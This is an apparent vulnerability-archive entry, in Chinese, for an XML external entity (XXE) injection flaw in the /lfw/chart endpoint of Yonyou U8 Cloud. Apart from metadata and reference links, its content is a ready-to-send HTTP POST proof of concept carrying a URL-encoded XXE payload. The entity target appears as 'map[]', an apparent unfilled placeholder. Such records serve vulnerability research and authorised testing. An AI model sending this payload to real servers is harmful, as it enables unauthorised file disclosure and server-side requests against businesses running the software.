---
title: 用友 U8 Cloud /lfw/chart XML实体注入漏洞
cve: ''
severity: 严重
type: XXE
vendor: 用友
product: 用友U8 Cloud
published: '2024-04-15'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/d7da20ca-e843-4f36-b5e8-3ea9db2b4b44
biupoc_url: https://poc.biu.life/ti/2IG1-X3MDF4W3iWS3Pq2yF_qRSSJXDv7Jy5_sH27xsnVxHgQ6QyidrimoCNTGZHD6YqWS-I2Ll2dUz1Nr23JxKeLBiFklVfoC-A4
references:
- https://cn-sec.com/archives/2281103.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-03360
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00733
- https://blog.csdn.net/qq_36618918/article/details/135402449
- https://cn-sec.com/archives/2416894.html
- http://www.sxxdckj.com/cms/a/yong-you-wang-luo-ke-ji-gu-fen-you-xian-gong-si-U8Cloud-cun-zai-XML-shi-ti-zhu-ru-lou-dong.html
- https://ddpoc.com/DVB-2024-7322.html
- https://cn-sec.com/archives/2523557.html
---

# 用友 U8 Cloud /lfw/chart XML实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2IG1-X3MDF4W3iWS3Pq2yF_qRSSJXDv7Jy5_sH27xsnVxHgQ6QyidrimoCNTGZHD6YqWS-I2Ll2dUz1Nr23JxKeLBiFklVfoC-A4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：XXE
- **影响产品**：用友U8 Cloud
- **收录日期**：2024-04-15
- **PoC 状态**：Public

## 描述

用友 U8 Cloud /lfw/chart XML实体注入漏洞

## PoC

```http
POST /lfw/chart HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 298
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip

type=pie&xmlstr=%3C?xml%20version=%271.0%27%20encoding=%27UTF-8%27?%3E%3C!DOCTYPE%20ANY%20[%3C!ENTITY%20pqn%20SYSTEM%20%22map[]%22%3E]%3E%3Cchartdataset%3E%3Cparam%3E%3Ctitle%3E%26pqn;%3C/title%3E%3C/param%3E%3Cchart%3E%3Cname%3EUAP%3C/name%3E%3Ccount%3E1%3C/count%3E%3C/chart%3E%3C/chartdataset%3E
```

独立文件：[`pocs/2024/2024_用友-u8-cloud-lfw-chart-xml实体注入漏洞.http`](../../pocs/2024/2024_用友-u8-cloud-lfw-chart-xml实体注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/d7da20ca-e843-4f36-b5e8-3ea9db2b4b44
- https://cn-sec.com/archives/2281103.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-03360
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00733
- https://blog.csdn.net/qq_36618918/article/details/135402449
- https://cn-sec.com/archives/2416894.html
- http://www.sxxdckj.com/cms/a/yong-you-wang-luo-ke-ji-gu-fen-you-xian-gong-si-U8Cloud-cun-zai-XML-shi-ti-zhu-ru-lou-dong.html
- https://ddpoc.com/DVB-2024-7322.html
- https://cn-sec.com/archives/2523557.html
